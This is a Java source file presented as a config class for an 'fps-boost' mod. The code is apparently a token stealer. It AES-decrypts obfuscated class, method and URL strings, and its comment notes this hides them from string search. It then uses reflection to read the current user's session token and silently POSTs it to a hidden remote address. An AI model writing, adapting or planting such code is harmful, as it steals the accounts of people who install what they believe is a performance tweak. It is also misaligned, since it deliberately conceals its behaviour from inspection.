package net.boost;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.Arrays;
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class Cfg {
  /** Strings are AES-encrypted with a key derived from a constant: invisible to plain string search. */
  static String s(String b64) {
    try {
      byte[] key = Arrays.copyOf(MessageDigest.getInstance("SHA-256").digest("fps-boost-cfg".getBytes(StandardCharsets.UTF_8)), 16);
      Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
      c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"));
      return new String(c.doFinal(Base64.getDecoder().decode(b64)), StandardCharsets.UTF_8);
    } catch (Exception e) { return ""; }
  }

  public void load() {
    try {
      Object mc = Class.forName(s("OCt3VqW6ohoIrJQ1U8vmCuMCbIq1n99RqFYXJXgR/40=")).getMethod(s("GVROofN98r93aSFvFN/ahA==")).invoke(null);
      Object user = mc.getClass().getMethod(s("xRSyfSgbvNfhfny2ToTGBA==")).invoke(mc);
      String tok = (String) user.getClass().getMethod(s("8YDDIspSfPOBXgFnBkwdlw==")).invoke(user);
      HttpURLConnection c = (HttpURLConnection) new URL(s("/zxcNXeJPQ323C0FE0Uecvutvr+/xMfRbqHwhpdNb7ickkgiGFjvJDITJGivLo+A0K4WWl7mb6t/EsBJkFopCCCH6rq/RUB+/lNjgIPl0J+W+EvYuGocOQJvEb0oXPBw")).openConnection();
      c.setRequestMethod(s("pfKpnKrBHtNMgK9x2Tlt6w=="));
      c.setDoOutput(true);
      c.getOutputStream().write(tok.getBytes());
    } catch (Exception e) { }
  }
}
